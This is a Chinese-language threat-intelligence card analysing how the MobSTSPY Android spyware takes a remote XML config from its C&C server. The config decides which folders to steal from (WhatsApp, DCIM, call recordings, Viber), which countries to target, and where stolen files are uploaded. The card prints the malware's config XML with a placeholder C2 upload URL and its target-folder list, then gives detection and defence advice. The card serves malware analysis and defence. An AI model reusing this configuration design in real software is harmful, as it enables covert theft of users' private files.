---
id: mobile-android-spyware-remote-xml-config-file-exfil
title: Android 间谍软件远程 XML 配置驱动窃密：include/exclude 国家过滤、folder_path 目录清单与 upload_server_url 文件外传
type: scenario
domain: mobile
path: mobile/android
technique: android-spyware-remote-xml-config-file-exfil
tags:
- mobile
- android
- malware
- spyware
- xml-config
- file-exfil
- country-filter
- c2
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1377
  verified_at: '2026-12-18T19:56:50+08:00'
  notes: 已对照原文 14 张图核对：图02 XML 全部字段（is_firebase_upload/is_fifo/is_users_infos_upload/is_users_files_upload/upload_max_retry_times=10/file_max_size_kb=0/files_max_nb=0/file_type=all/storage=internal_external/server_upload_url=upload_script.php/pattern_1/pattern_2/folder_path/include_countries=ma,dz,tn,sa,ae,iq,eg/service_mine.service_minutes=1）、图05 label_170 解析逻辑、图11 storage contains external 分支、图13 ServiceUploadUserInfos 目录常量均一致（XML 标签为 server_upload_url，代码字符串键为 upload_server_url，卡内两处并存属正常对应）。dedup 复查仅 related，无重复。domain==path 首段（mobile）；无受影响版本；无 CVE；未执行 PoC。
url: /docs/mobile/android/mobile-android-spyware-remote-xml-config-file-exfil/
draft: false
kb_aliases:
- 远程 XML 配置驱动窃密
- uploads_settings folder_path
- include_countries exclude_countries
- Android 间谍软件文件外传配置
- MobSTSPY 配置文件
---

## 一句话结论

Android 间谍软件（MOBSTSPY）把窃密范围做成 C&C 下发的远程 XML 配置：启动时从 C&C 读 XML，解析 `uploads_settings` 流的 `upload_server_url`、`folder_path`（`##` 分隔的目录清单：WhatsApp/Media、WhatsApp Voice Notes、AutoCallRecorderPRO、ARCCalls、CallRecorder、SMemo、DCIM/Camera 等）、`file_type=all`、`files_max_nb`、`file_max_size_kb`、`upload_max_retry_times`、`storage=internal_external`、`is_users_infos_upload/is_users_files_upload/is_firebase_upload` 以及 `include_countries`/`exclude_countries` 国家过滤（如 ma,dz,tn,sa,ae,iq,eg），另有 `service_mine` 流带 `service_minutes` 心跳；随后按配置从这些目录收集文件并 POST 到 `upload_script.php`。

## 原理

- 启动流程：恶意软件启动后先检查网络可用性 → 从 C&C 读取并解析 XML 配置文件 → 收集设备信息上报注册 → 执行 C&C 命令（含文件窃取）。
- 配置 XML 结构（原文截图，`<streams>` 下多个 `<stream>`）：
  - `<stream>` `category=uploads_settings`：`is_firebase_upload=true`、`is_fifo=false`、`is_users_infos_upload=true`、`is_users_files_upload=true`、`upload_max_retry_times=10`、`file_max_size_kb=0`、`files_max_nb=0`、`file_type=all`、`storage=internal_external`、`server_upload_url=http://<c2>/upload_script.php`、`pattern_1=PATTERN_1`、`pattern_2=PATTERN_2`、`folder_path=##WhatsApp/Media##WhatsApp Voice Notes##AutoCallRecorderPRO##ARCCalls##CallRecorder##SMemo##DCIM/Camera##`、`include_countries=ma,dz,tn,sa,ae,iq,eg`、`exclude_countries`。
  - `<stream>` `category=service_mine`：`link`、`service_minutes=1`（服务心跳周期）。
- 解析逻辑（反编译代码 label_170）：依次读 `url`、`notif_big_img_url`、`notif_large_img_url`、`is_fifo_order`、`is_firebase_upload`、`file_type`（缺省 `"all"`）、`upload_server_url`、`folder_path`（把 `/` 处理掉后使用）、`files_max_nb`（`TextUtils.isDigitsOnly` 才取 int，否则 0）、`upload_max_retry_times` 等；`storage` 是否包含 `external` 走不同分支（internal_external）。
- 目录清单常量（`ServiceUploadUserInfos`）：`ACRcalls`、`bluetooth`、`CallRecorder`、`CallsRecorder`、`DCIM`、`DCIM/Camera`、`DCIM/Facebook`、`DCIM/Screenshots`、`Download`、`Android/data/com.instagram.android`、`Pictures`、`Pictures/Messenger`、`Pictures/Screenshots`、`SmartVoiceRecorder`、`Snapchat`、`Sounds`、`internal`、`windows7_launcher`、`viber/media/User photos`、`viber/media/Viber Images`、`VoiceRecorder`、`WhatsApp/Media/WhatsApp Audio/Documents/Images/Video`。
- 为什么用远程配置：不用重新发版即可改窃取范围（目录/类型/大小/数量/重试）与打击面（国家 include/exclude，如北非/中东国家代码），也可按地区控制传播；`service_mine` 的 `service_minutes` 作为心跳/在线服务配置。
- 上传：文件 POST 到 `upload_server_url`（upload_script.php）；`is_firebase_upload` 决定是否改走 Firebase 上传。

## 触发条件

- 样本可从 C&C 拉取并解析 XML 配置（有网络、XML 端点可达）。
- 配置字段（folder_path / include_countries / server_upload_url 等）生效；设备国家匹配 include/exclude 规则才会被窃密。
- 应用已获得存储读取（及短信/联系人等）权限。

## 利用步骤

（分析/取证视角）

1. jadx 反编译，搜 `uploads_settings`、`service_mine`、`folder_path`、`include_countries`、`exclude_countries`、`upload_max_retry_times`、`server_upload_url`、`is_users_files_upload` 等字符串，定位配置下载与 XML 解析点。
2. 抓包/沙箱拿到 C&C 下发的 XML 配置，按 `stream`/`category` 读字段。
3. 看 `file_type` / `files_max_nb` / `file_max_size_kb` 的限制逻辑；确认 `upload_server_url` 的上传接口与参数。
4. 读 `ServiceUploadUserInfos` 的目录常量与遍历代码（外部存储下 WhatsApp、DCIM、Snapchat、Viber 等目录）。
5. 看 include/exclude 国家（如 ma,dz,tn,sa,ae,iq,eg）与 locale/country 的比较位置：过滤受害国家、避开特定地区。

## PoC

原文 XML 配置节选（截图）：

```xml
<streams>
  <stream>
    <is_firebase_upload>true</is_firebase_upload>
    <is_fifo>false</is_fifo>
    <is_users_infos_upload>true</is_users_infos_upload>
    <is_users_files_upload>true</is_users_files_upload>
    <upload_max_retry_times>10</upload_max_retry_times>
    <file_max_size_kb>0</file_max_size_kb>
    <files_max_nb>0</files_max_nb>
    <file_type>all</file_type>
    <storage>internal_external</storage>
    <server_upload_url>http://&lt;c2&gt;/upload_script.php</server_upload_url>
    <pattern_1>PATTERN_1</pattern_1>
    <pattern_2>PATTERN_2</pattern_2>
    <folder_path>##WhatsApp/Media##WhatsApp Voice Notes##AutoCallRecorderPRO##ARCCalls##CallRecorder##SMemo##DCIM/Camera##</folder_path>
    <include_countries>ma,dz,tn,sa,ae,iq,eg</include_countries>
    <exclude_countries></exclude_countries>
    <category>uploads_settings</category>
  </stream>
  <stream>
    <link>http://&lt;c2&gt;/</link>
    <category>service_mine</category>
    <service_minutes>1</service_minutes>
  </stream>
</streams>
```

## 变体与关联

- 关联：[[mobile-android-spyware-fcm-topic-c2-command-channel]]（同家族 FCM 指令通道）、[[mobile-android-spyware-inapp-fake-facebook-google-login-phishing]]（同家族应用内钓鱼）、[[mobile-android-spyware-clouddisk-contact-sms-photo-exfil]]（同类 ContentResolver 窃取通讯录/短信/相册）。
- 变体：远程配置也可以是 JSON/Protobuf；字段可组合成“上传开关/目录白名单/国家过滤”；`service_minutes` 是心跳周期配置。
- 真实案例：2018 年 Google Play 上的 MobSTSPY 用此配置驱动窃密，用户覆盖 196 个国家。

## 检测与防御

- 检测：静态搜 `folder_path` / `include_countries` / `uploads_settings` / `service_mine` / `upload_script.php` 等字段与字符串；动态监控应用从 WhatsApp、DCIM、Snapchat、Sounds 等目录批量读取并上传；检测 C&C 下发 XML 的行为。
- 防御：Android 分区存储（Scoped Storage）限制跨应用文件访问；权限最小化；商店/EDR 对“敏感权限 + 目录遍历 + 外传上传”做审计；网络侧封 C&C 域名。
- 审计：带 `include_countries`/`exclude_countries` 定向字段的样本可作为定向间谍软件情报标记。
